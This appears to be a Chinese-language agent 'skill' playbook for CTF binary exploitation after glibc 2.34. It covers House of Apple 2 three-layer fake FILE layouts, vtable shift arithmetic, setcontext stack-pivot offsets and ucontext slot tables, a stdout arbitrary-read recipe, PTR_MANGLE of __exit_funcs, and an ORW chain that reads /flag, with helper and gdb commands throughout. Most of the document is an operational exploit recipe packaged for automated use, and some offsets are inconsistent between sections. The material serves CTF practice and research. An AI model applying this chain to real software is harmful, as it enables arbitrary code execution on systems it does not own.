---
name: pwn-heap-fsop-iofile
title: "FSOP：House of Apple 2 / stdout 任意读 / setcontext ORW"
category: binary-pwn
stages: [exploitation, verification]
triggers: [fsop, house of apple, house of kiwi, house of cat, iofile, stdout leak, setcontext, exit funcs, wide vtable]
summary: "glibc 2.34+ 没有 hook 之后的四条执行流路线与它们的可判定落点：House of Apple 2 三层伪造（FILE→wide_data→wide_vtable 0x68）、_IO_wfile_jumps 偏移怎么算、setcontext 在目标 libc 上的真实 pivot 偏移、stdout 0xfbad1800 任意读、_exit_funcs 的 PTR_MANGLE。"
offline_ready: true
author: 4nubisr00t
license: Apache-2.0
version: "1.0.0"
os_support: [wsl, linux, windows]
requires_bins: [python3, gdb, pwndbg, readelf, one_gadget]
required_mcp_tools: [re-mcp, ghidra-reva-mcp, kali-mcp, canvas_upsert_node, canvas_group_nodes]
examples:
  - "2.42 实测：helper.py setcontext-scan --libc libc.so.6 给出 pivot=+0x35 `mov rsp,[rdx+0xa0]`（基址 rdx，不是 rdi），rax 被 xor eax,eax 清掉；同 libc 的 _IO_wfile_jumps=0x1e6228、_IO_wdoallocbuf 里是 `call [rax+0x68]`"
  - "2.31 转 2.35 口径：__free_hook 只剩符号（2.42 实测仍在 0x1ee1c8 但无调用点），改走 _IO_list_all → fake FILE(_flags='  sh;', write_ptr=1, vtable=_IO_wfile_jumps) → wide_vtable[0x68]=system，触发点 exit()"
---

# FSOP：House of Apple 2 / stdout 任意读 / setcontext ORW (`pwn-heap-fsop-iofile`)

> 一句话：**2.34 之后没有 hook 了，执行流只剩四扇门：`_IO_list_all` 的 vtable 链、`setcontext` 的寄存器加载、`_IO_str_jumps` 的 `_IO_str_overflow`、`__exit_funcs` 的退出处理器。** 每扇门都有必须实测的落点，抄偏移必死。

## 0. 判据表：现在该不该往下走

| 手上的状态 | 能否往下走 | 缺的那一件 |
| --- | --- | --- |
| 目标 glibc < 2.34，手里还有 `__free_hook` 可写 | ✗（不要走本 skill） | 先打 hook：转 `pwn-heap-unsorted-largebin` |
| glibc ≥ 2.34，能写一段**连续 0x1c8 字节**且知道其地址 | ✓ | —（Apple 2 的载体够了） |
| 已知 libc 基址但不知 `_IO_wfile_jumps` 偏移 | ✗ | `helper.py offsets --libc libc.so.6` 或 `readelf -sW libc.so.6 \| grep _IO_wfile_jumps` |
| 不知道 `setcontext` 的 pivot 偏移与基址寄存器 | ✗ | `helper.py setcontext-scan --libc libc.so.6`（2.42 实测是 `+0x35` 且基址 rdx） |
| 能写 `_IO_list_all` 且其当前值是 `_IO_FILE_plus *` | ✓ | —（改成一个合法 fake FILE 的基址） |
| 能写 `_IO_list_all` 但 fake FILE 的 `_chain` 是垃圾 | ✗ | 2.35+ 会沿 `_chain` 继续遍历 → 链表要能终止（`_chain = 0` 或指向真 FILE） |
| 没有 `_IO_wfile_overflow` 断点回显 | ✗ | `b _IO_wfile_overflow` 看 rdi 是否等于 fake FILE、断没断到 |
| 目标 2.39/2.42 且照抄了别处的 `setcontext+61` | ✗ | 实测：2.42 是 `+0x35`（`mov rsp,[rdx+0xa0]`），偏移与寄存器都可能变 |

## 1. 2.34 之后的四扇门

### 1.1 四条替代路（先选门再谈布局）

| 路线 | 前置 | 落点 | 触发 |
| --- | --- | --- | --- |
| **FSOP / House of Apple 2** | 伪造 `_IO_FILE_plus` + `_IO_wide_data` + `_wide_vtable` | `wide_vtable[0x68]`，rdi = fake FILE | `exit()` / `main` 返回 → `_IO_flush_all_lockp` |
| **`setcontext+?`** | 一条能调任意函数指针且 rdi 可控的原语 | ucontext 的 rsp/rip/regs 槽 | 常被前一条调用（`__doallocate = setcontext`），也可来自任意 call 原语 |
| **`_IO_str_jumps` / `_IO_str_overflow`** | 能伪造 `_IO_strfile`（`_allocate_buffer` 在 0xe0） | `_allocate_buffer(buf, size)` | `_IO_str_overflow` 里 `(*_allocate_buffer)(...)` |
| **`__exit_funcs`** | 能写 `__exit_funcs` 链表且知道 mangled 值 | `fns[i].flavor` 被 `PTR_DEMANGLE` 后调用 | `exit()` → `__run_exit_handlers` |

2.34+ 对 `_IO_str_overflow` 的额外约束：入口处校验 vtable 与 `_IO_str_jumps` 的距离
（`(vtable - _IO_str_jumps) > sizeof(struct _IO_str_fields)` 之类），所以伪造 vtable 指到堆里会被拒；
**绕法是仍用 `_IO_str_jumps` / `}_IO_str_jumps` 家族里的真实表地址**，只改 `_IO_strfile` 的 `_allocate_buffer` 字段。

### 1.2 静态怎么认 + 动态怎么证 + 数字怎么记

- 静态：反编译里找 `exit(`、`__run_exit_handlers` 调用点（main 末尾 `return` 也算）；找能写 `_IO_list_all` 的 8 字节写；找 `setcontext` 的调用（`siglongjmp`/协程库）。
- 动态：`b _IO_flush_all_lockp`（无符号时断 `_IO_cleanup`）；`b *(_IO_list_all)` 的链头；`x/4gx &_IO_list_all`。
- 数字：`_IO_list_all` 当前值、fake FILE 地址、`wide_vtable+0x68` 的值必须三个都在证据里。

## 2. House of Apple 2：三层结构与落点算术

### 2.1 三层

```
fake_file (0xE0)                     fake_wide (0xE8)                  fake_vtable
 0x00 _flags   = "  sh;"               0x18 _IO_write_base = 0           0x68 __doallocate = target
 0x20 _IO_write_base = 0              0x20 _IO_write_ptr  = 1
 0x28 _IO_write_ptr  = 1              0x30 _IO_buf_base   = 0
 0x30 _IO_write_end  = 1              0x38 _IO_buf_end    = 0
 0xa0 _wide_data     = fake_wide      0xe0 _wide_vtable   = fake_vtable
 0xc0 _mode          = 0
 0xd8 vtable          = _IO_wfile_jumps(±shift)
```

调用链（每步都能下断点）：

```
exit() / main 返回
  → __run_exit_handlers → _IO_cleanup → _IO_flush_all_lockp
  判据：_mode<=0 时 _IO_write_ptr(1) > _IO_write_base(0)
  → _IO_OVERFLOW(fake_file)          = vtable[0x18] = _IO_wfile_overflow
      （_IO_wfile_overflow 头两条：test byte [rdi],0x8 → 不为 0 就返回；
        test byte [rdi+1],0x8 即 0x800 → 走"正在写"分支）
  → 读 [rdi+0xa0]=wide → 读 [wide+0x18]=0 → 走 _IO_wdoallocbuf
  → _IO_wdoallocbuf: [wide+0x30]==0 → rax=[wide+0xe0] → call qword [rax+0x68], rdi 仍是 fake_file
```

### 2.2 为什么 vtable 要给 `_IO_wfile_jumps - 0x20`（以及什么时候给 0）

实测（2.42，`_IO_file_jumps`/`_IO_wfile_jumps` 逐槽 dump 与符号精确对齐）：

- `_IO_wfile_jumps + 0x18 == _IO_wfile_overflow`；
- `_IO_file_jumps + 0x18 == _IO_file_overflow`；`_IO_file_jumps + 0x68 == _IO_file_doallocate`；
- `_IO_wdoallocbuf` 里是 `ff 50 68` = `call qword [rax+0x68]`（**0x68，不是 0x60**）。

所以"让某个槽落到 `_IO_wfile_overflow`"是一个纯算术：`vtable + slot = _IO_wfile_jumps + 0x18` →
`shift = 0x18 - slot`。

| 触发路径读的槽 | slot | shift | vtable 值 |
| --- | --- | --- | --- |
| `_IO_OVERFLOW`（`_IO_flush_all_lockp` 走这条，2.42 实测） | 0x18 | 0 | `_IO_wfile_jumps` |
| `__xsputn`（`fwrite`/`_IO_sputn` 型路径） | 0x38 | **-0x20** | `_IO_wfile_jumps - 0x20` |

`helper.py apple2 --vtable-slot 0x18` 给 0、`--vtable-slot 0x38` 给 -0x20，并在 `preconditions` 里写明本次靠哪个槽。
**不要背 `-0x20`**：它是"0x38 槽"的答案；照抄到 0x18 槽的路径上会读到 `_IO_wfile_jumps - 8`（前一张表的尾巴），
表现是 `_IO_wfile_overflow` 断点永远打不中。

### 2.3 `_IO_wdoallocbuf` 的落点为什么能指堆

`_IO_wdoallocbuf` 里取 `rax = [wide+0xe0]` 后直接 `call [rax+0x68]`，**没有再走 `IO_validate_vtable`**；
需要过段校验的只有文件级 vtable（`IO_validate_vtable` 要求落在 `__start___libc_IO_vtables..__stop___libc_IO_vtables`）。
所以：文件 vtable 只能用真实表（`_IO_wfile_jumps±shift`），wide 层的 `_wide_vtable` 可以放堆上。

### 2.4 `_mode` 的两种走法

| 走法 | 需要的字段 | flush 判据 |
| --- | --- | --- |
| `_mode <= 0`（helper 默认） | 文件级 `_IO_write_base=0`、`_IO_write_ptr=1` | `_IO_write_ptr > _IO_write_base` |
| `_mode > 0` 且 `_vtable_offset == 0` | wide 级 `_IO_write_ptr=1`、`_IO_write_base=0` | `wide->write_ptr > wide->write_base` |

两种走法的共同点：`_flags` 的低字节必须清掉 `0x8`（`_IO_NO_WRITES`），且 `0x800`（`_IO_CURRENTLY_PUTTING`）保持清零，
否则进不了 `_IO_wdoallocbuf` 分支。

## 3. `setcontext`：偏移与基址寄存器必须实测

### 3.1 2.42 实测（Debian GLIBC 2.42-13，`libc.so.6` sha256 见 §7）

```
python3 scripts/helper.py setcontext-scan --libc ./libc.so.6
setcontext : 0x462c0   (libc 2.42)
pivot      : +0x35  @ 0x462f5   mov rsp, [rdx+0xa0]   基址寄存器=rdx
uc slots   : rdi 0x68  rsi 0x70  rbp 0x78  rbx 0x80  rdx 0x88  rcx 0x98  rsp 0xa0  rip 0xa8
             r12 0x48  r13 0x50  r14 0x58  r15 0x60  r8 0x28  r9 0x30
rax 被清   : True
note       : 基址是 rdx：__doallocate(fp) 只保证 rdi=fp，rdx 是垃圾；要么跳 setcontext 入口，要么先找 mov rdx,rdi
```

字节佐证（`setcontext` 头部）：`57`(push rdi) → `48 8d b7 28 01 00 00`(lea rsi,[rdi+0x128]) →
`… 0f 05`(syscall rt_sigprocmask) → `5a`(pop rdx) → `48 8b a2 a0 00 00 00`(mov rsp,[rdx+0xa0]) →
`48 8b 9a 80 00 00 00`(mov rbx,[rdx+0x80]) → `… 48 8b 8a a8 00 00 00`(mov rcx,[rdx+0xa8]) → `51`(push rcx) →
`48 8b 7a 68`(mov rdi,[rdx+0x68]) → `… 31 c0 c3`(xor eax,eax; ret)。

三条硬结论：

1. **入参副本在 rdx**（`push rdi` 配对 `pop rdx`），所以 `mov rsp,[rdx+0xa0]` 里的 ucontext 基址是 rdx 不是 rdi；
2. 结尾 `xor eax,eax` → **rax 槽位无效**（`0x90` 写了也没用）；
3. 跳到 `setcontext` 入口（而不是 +0x35）需要：`[base+0xe0]` 是可写指针（`fnstcw [rcx]` 写 2 字节）、
   `[base+0x1c0]` 可读（`ldmxcsr`）、`[base+0x128]` 可读（sigmask）。所以伪造块要 **≥ 0x1c8 字节**。

### 3.2 2.35 口径（必须在目标 libc 上复核）

- 2.35 上常引用的入口是 **`setcontext + 0x3d`（+61）**，机器码 `mov rsp, [rdi+0xa0]`，随后
  `mov rcx,[rdi+0xa8]; push rcx; …; mov rsp,[rdi+0xa0]` 一串寄存器加载，rdi 直接指向 ucontext；
- 该偏移与基址寄存器**在两个版本间不同**，所以判定一律以 `helper.py setcontext-scan --libc` 的输出为准，
  判据是"pivot 指令的 `mov rsp,[?+0xa0]` 与它的基址寄存器"。

### 3.3 ucontext 槽位表（2.42 实测，`base + offset`）

| 槽 | 偏移 | 备注 |
| --- | --- | --- |
| r8 / r9 | 0x28 / 0x30 | |
| r12..r15 | 0x48 / 0x50 / 0x58 / 0x60 | 0x60 与 `_markers` 同偏移 |
| rdi | 0x68 | 与 `_IO_FILE._chain` 同偏移 |
| rsi | 0x70 | 与 `_fileno/_flags2` 同偏移（4+4 字节） |
| rbp | 0x78 | 与 `_old_offset` 同偏移 |
| rbx | 0x80 | 与 `_cur_column/_vtable_offset/_shortbuf` 同偏移 |
| rdx | 0x88 | 与 `_lock` 同偏移 |
| rax | 0x90 | **2.42 被 `xor eax,eax` 清零，无效** |
| rcx | 0x98 | 与 `_codecvt` 同偏移 |
| rsp | 0xa0 | 与 `_wide_data` 同偏移 → 伪造 FILE 即伪造栈 |
| rip | 0xa8 | 与 `_freeres_list` 同偏移 |

**rsp(0xa0) == `_wide_data` 这一格是整条链的枢纽**：`_wide_data` 必须等于 `uc.rsp`，
所以伪造的 `_IO_wide_data` 就摆在你想要的栈位置；wide 结构前 0x18 字节不是 ROP 槽（`[wide+0x18]` 必须为 0），
用 `add rsp, 0x38; ret` 之类跳过到 0x40 之后再把 ROP 链铺开。

## 4. `_IO_2_1_stdout_` 任意读

```bash
python3 scripts/helper.py stdout-leak --target 0x7ffff7e00000 --len 0x40 --stdout 0x7ffff7f085c0 --restore
```

```
0x0    _flags         0xfbad1800
0x8    _IO_read_ptr   0x0
0x10   _IO_read_end   0x0
0x18   _IO_read_base  0x0
0x20   _IO_write_base 0x7ffff7e00000
0x28   _IO_write_ptr  0x7ffff7e00040
0x30   _IO_write_end  0x7ffff7e00040
0x38   _IO_buf_base   0x0
0x40   _IO_buf_end    0x0
```

三条纪律：

1. `0xfbad1800` = MAGIC|`0x1000`(IS_APPENDING)|`0x800`(CURRENTLY_PUTTING)，**不要带 0x8**(`_IO_NO_WRITES`)；
2. 改完必须触发一次 flush（`printf`/`puts`/`fflush(stdout)`/`exit`），否则什么都没写出去；
3. 泄露完立刻把 `_flags` 改回 `0xfbad2887`，并把 `write_base/write_ptr` 写回原值——否则后续输出全乱或直接崩。

## 5. House of Kiwi / House of Cat / `_exit_funcs`

### 5.1 House of Kiwi（走 `__malloc_assert` 与 `stderr`）

触发点不是 `exit()` 而是"触发 malloc 断言"：`__malloc_assert` 里会 `fflush(stderr)` 并走
`_IO_file_jumps` 的 `__overflow`/`__xsputn` 链，因此**前提是 `_IO_file_jumps` 及其指向的函数保持有效**，
再把 `_IO_2_1_stderr_` 的 `_write_base/_write_ptr/_buf_base/_buf_end` 改成你的目标。
判据：`b __malloc_assert` 能断到，且 `x/4gx &_IO_2_1_stderr_` 显示你改的四个指针。

### 5.2 House of Cat（`_IO_wfile_jumps` + `_IO_wfile_seekoff` 路径）

它不要求 `_wide_data->_IO_write_base == 0` 这一串前置，而是从 wide 的 `_IO_buf_base/_IO_buf_end` 做
"读缓冲"侧的伪造；2.39+ 内部步进有改动，落点同样要 `b` 一遍。

### 5.3 `_exit_funcs` 与 PTR_MANGLE

`__run_exit_handlers` 逐条取 `cur->fns[i]`，2.34+ 的 `flavor` 存的是 **mangled 函数指针**：
`mangle(p, guard) = rol(p ^ guard, 17)`（64 位；32 位 `rol 9`），`guard` 在 TLS `fs:0x30`。

```bash
python3 scripts/helper.py ptr-mangle --value 0x7ffff7fc4be0 --guard 0x1234567890 --mode mangle
# result = 0xffdb875466e00000   expr = rol(0x7ffff7fc4be0 ^ 0x1234567890, 17)
```

判据：写进去的值必须等于 `rol(target ^ guard, 17)`，且 `guard` 用 gdb `p/x *(unsigned long*)($fs_base+0x30)` 现取。
`__exit_funcs` 通常不是导出符号（`readelf -sW libc.so.6 | grep __exit_funcs` 多半空）→ 用 libc-database 或 `p &__exit_funcs`。

## 6. glibc / 架构差异矩阵

| 版本 | 关键变化 | 对 FSOP 的后果 |
| --- | --- | --- |
| 2.23 | 无 tcache、无 vtable 校验 | `_IO_str_jumps` 直接改 vtable 就行 |
| 2.26 | tcache 引入 | 与 FSOP 无关 |
| 2.27 | tcache 无 key | 同上 |
| 2.29 | unlink/unsorted 校验 | 与 FSOP 无关 |
| 2.31 | hooks 仍在 | 最短路径是 `__free_hook`，FSOP 作备份 |
| 2.32 | Safe-Linking | 与 FSOP 无关（写的是 FILE 结构） |
| 2.34 | 移除 hook 语义；`_IO_str_overflow` 加 vtable 距离校验 | 四扇门取代 hook |
| 2.35 | `_wide_data` + `_IO_wfile_jumps` 成主力 | Apple 2 需要三层伪造 |
| 2.39 / 2.42 | 内部步进改动；`setcontext` pivot 落到 +0x35 且基址是 rdx（2.42 实测） | 断点复核，不抄偏移 |

架构差异：AArch64 的 `_IO_FILE` 字段偏移与 x86-64 相同（8 字节指针），但 `setcontext` 的槽位按
`ucontext_t` 的 `__ucontext` 布局（`uc_mcontext` 从 0xa0 起，`mov sp, [x0+0xa0]`），必须用 `--libc` 扫；
32 位 `PTR_MANGLE` 是 `rol 9`。

## 7. 上游衔接：消费 `handoff.json`

```python
import json
h = json.load(open("artifacts/handoff.json"))
assert h["bits"] == 64 and h["endian"] == "little"          # ucontext 槽位表按 x86-64 的
prot = h["protections"]
assert prot["got_writable"] or prot["relro"] in ("none", "partial")   # 有 GOT 写就不用绕 FSOP
# 关键：2.34+ 才有本 skill 的必要性；版本靠泄露或 libc_hint + 远端版本串确认
needed = h["imports"]["dangers"]
has_exit = any(d["symbol"] in ("exit", "__run_exit_handlers") for d in needed)
# 没有 exit 的样本 → flush 触发点只能选 main 返回或 abort 路径（House of Kiwi）
```

读法约定：地址 `int(x, 16)`；`plt_index` 可能是 `"?"`；`seccomp.verdict == "present"` 时先看放行了哪些 syscall
（`open/read/write` 才能做 ORW，`execve` 被拦就要把 shell 链改成 ORW）。

没有交接包时自补：

```bash
readelf -sW ./pwn | grep -E ' exit@| __run_exit_handlers| setcontext'
readelf -sW libc.so.6 | grep -E ' _IO_wfile_jumps| _IO_list_all| _IO_2_1_stdout_| setcontext'
gdb -q ./pwn -ex 'b exit' -ex run -ex 'x/2gx &_IO_list_all' -ex 'p &_IO_wfile_jumps'
```

## 8. 画布记录：利用链落点

```python
canvas_upsert_node(node_id="ev_stdout_leak_7ffff7e00000", title="证据：stdout 0xfbad1800 任意读",
    kind="evidence", summary="把 _IO_write_base/ptr 设成 target/target+len，下一次 printf 吐出 0x40 字节；随后把 _flags 还原成 0xfbad2887。",
    parent_ids=["cap_heap_edit"], edge_label="leaks", address="0x7ffff7f725c0",
    extracted_data=[{"label": "stdout", "value": "0x7ffff7f725c0", "note": "base+0x1e85c0"},
                    {"label": "flags", "value": "0xfbad1800", "note": "MAGIC|IS_APPENDING|CURRENTLY_PUTTING"},
                    {"label": "restore", "value": "0xfbad2887", "note": "泄露完立刻改回"},
                    {"label": "len", "value": "0x40", "note": "write_ptr-write_base"}],
    evidence_path="artifacts/stdout_leak.txt")

canvas_upsert_node(node_id="cap_apple2_three_layers", title="能力：House of Apple 2 三层伪造",
    kind="capability", summary="fake_file(0x5555555592a0) → _wide_data(0x5555555594a0) → _wide_vtable(0x5555555596a0)，[+0x68]=setcontext；vtable 用 _IO_wfile_jumps 的 0x18 槽。",
    parent_ids=["ev_stdout_leak_7ffff7e00000"], edge_label="escalates", address="0x5555555592a0",
    extracted_data=[{"label": "fake_file", "value": "0x5555555592a0"},
                    {"label": "fake_wide", "value": "0x5555555594a0"},
                    {"label": "fake_vtable", "value": "0x5555555596a0"},
                    {"label": "doallocate_off", "value": "0x68", "note": "2.42 实测 call [rax+0x68]"},
                    {"label": "vtable", "value": "0x7ffff7f70228", "note": "_IO_wfile_jumps, shift 0"},
                    {"label": "list_all", "value": "0x7ffff7f724c0", "note": "_IO_list_all 被改成 fake_file"}],
    evidence_path="artifacts/apple2_layout.txt")

canvas_upsert_node(node_id="act_setcontext_orw", title="动作：setcontext → ORW 链",
    kind="action", summary="__doallocate 调 setcontext（2.42 入口，rdi=fake_file 即 ucontext）；rsp 槽 0xa0 == _wide_data，rip 槽 0xa8 == 跳过 wide 的 gadget，随后 open/read/write 读 /flag。",
    parent_ids=["cap_apple2_three_layers"], edge_label="pivots", address="0x7ffff7dd02c0",
    extracted_data=[{"label": "setcontext", "value": "0x7ffff7dd02c0", "note": "base+0x462c0"},
                    {"label": "pivot", "value": "+0x35", "note": "mov rsp,[rdx+0xa0]，基址 rdx"},
                    {"label": "uc_rsp", "value": "0x5555555594a0", "note": "== _wide_data"},
                    {"label": "uc_rip", "value": "0x7ffff7dfb0c0", "note": "add rsp,0x38; ret 型"},
                    {"label": "guard", "value": "n/a", "note": "本链不走 exit_funcs"}],
    evidence_path="artifacts/setcontext_scan.txt")

canvas_group_nodes(group_id="grp_chain_apple2", title="利用链：Apple 2 → setcontext → ORW",
    summary="stdout 泄露拿基址、三层伪造拿调用、setcontext 拿寄存器、ORW 拿 flag；每段都带实测偏移与断点回显。",
    member_ids=["ev_stdout_leak_7ffff7e00000", "cap_apple2_three_layers", "act_setcontext_orw"],
    parent_ids=["bin_pwn_401000"], collapsed_default=True)
```

边只有四种：`leaks`（泄露）、`escalates`（能力升级）、`pivots`（落执行流）、`verifies`/`refutes`（断点是否命中）。

## 9. 验收清单（硬指标）

- [ ] `helper.py offsets --glibc 2.35` 输出里每个字段都有"来源"标注，且 `--libc` 解析出真实符号偏移（不是 unknown）
- [ ] 目标 libc 上 `setcontext-scan` 的 `pivot.offset` 与 `base_reg` 已记录（2.42: +0x35 / rdx；2.35 需现测）
- [ ] `b _IO_wfile_overflow` 断到了，且 `$rdi == fake_file`（不是 fake_wide、不是 fake_vtable）
- [ ] 断点处 `x/2gx $rdi` 的 `_flags` 低字节 `& 0x8 == 0`、`_wide_data` 指向 fake_wide
- [ ] `_IO_list_all` 的值 == fake_file 基址（2.35+ 是 `_IO_FILE_plus *`，不是 +8）
- [ ] `exit()` / main 返回后确实进到 `_IO_flush_all_lockp`（`b _IO_flush_all_lockp` 在列）
- [ ] `_wide_data->_IO_write_base == 0`、`_IO_buf_base == 0`、`_wide_vtable` 指向伪造表且 `+0x68` == target
- [ ] 走 setcontext 时 fake 块 ≥ 0x1c8 字节，`[+0xe0]` 指向可写地址
- [ ] stdout 泄露后 `_flags` 已还原为 `0xfbad2887`，后续 `printf` 正常回显
- [ ] `artifacts/` 里有 offsets 表、setcontext-scan 输出、apple2 布局三份文本

## 10. 坑点自查

| 现象 | 根因 | 处置 |
| --- | --- | --- |
| `_IO_wfile_overflow` 断点打不中 | vtable shift 用错（抄了 -0x20 但路径读的是 0x18 槽） | `apple2 --vtable-slot 0x18/0x38` 重算；`x/gx (vtable+0x18)` 看是不是 `_IO_wfile_overflow` |
| 断到了但 `$rdi` 不是 fake_file | `_IO_list_all` 写了 `fake_file+8` 或写到了别的 FILE | `x/gx &_IO_list_all` 对照 |
| 进了 `_IO_wfile_overflow` 又立刻返回 | `_flags` 低字节带了 `0x8`（`_IO_NO_WRITES`） | 用 `"  sh;"` 或显式 `--flags`；`p/x *(int*)$rdi` 看低字节 |
| 崩在 `_IO_wdoallocbuf` 的 `call [rax+0x68]` 之前 | `[wide+0x30]`（`_IO_buf_base`）不是 0，直接 ret | 把 wide 0x30 清 0 |
| 崩在 `_IO_flockfile` | 走了 `_IO_flush_all()`（do_lock=1），`_lock`(0x88)=0 | `_lock` 给可写地址，或把 `_flags & 0x8000`（`_IO_USER_LOCK`）置上 |
| 2.42 上 `setcontext+0x61` 崩在 `mov rsp,[rdi+0xa0]` | 该版本 pivot 是 +0x35 且基址 rdx | 用 `setcontext-scan` 的实测偏移；或跳 setcontext 入口 |
| `rax` 设了没用 | 2.42 结尾 `xor eax,eax` | 用 rdi/rsi/rdx/rcx 槽，或换 gadget |
| 写 `__free_hook` 毫无反应 | 2.34+ 只剩兼容符号 | 转本 skill 的 FSOP 路线 |
| 泄露输出为空或半截 | 没 flush / 目标地址不可读 | `fflush(stdout)`；先用可读地址验一次；查 `write_end >= write_ptr` |
| `_IO_list_all` 改成 fake 后进程直接崩在 `_chain` | 2.35+ 遍历 `_chain`，fake 的 `_chain` 是垃圾 | `_chain = 0` 或指向一个真 FILE |
